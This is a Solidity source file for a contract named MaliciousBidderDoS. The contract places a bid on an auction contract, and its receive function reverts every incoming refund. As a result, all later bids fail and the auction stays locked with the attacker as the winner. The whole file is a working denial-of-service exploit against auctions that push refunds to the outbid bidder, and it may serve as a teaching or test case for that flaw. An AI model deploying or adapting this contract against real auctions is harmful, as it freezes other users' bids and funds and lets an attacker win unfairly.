// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IAuctionManager {
    function bid() external payable;
}

/**
 * @title MaliciousBidderDoS
 * @notice Bids on AuctionManager, then refuses all incoming Ether refunds.
 * Causes all future bids to revert, permanently winning and freezing the auction!
 */
contract MaliciousBidderDoS {
    IAuctionManager public targetAuction;
    address public owner;

    constructor(address _targetAuction) {
        targetAuction = IAuctionManager(_targetAuction);
        owner = msg.sender;
    }

    function attackBid() external payable {
        targetAuction.bid{value: msg.value}();
    }

    // Revert all refunds sent to this contract!
    receive() external payable {
        revert("DoS Attacker: Refunds rejected! Auction permanently locked.");
    }
}
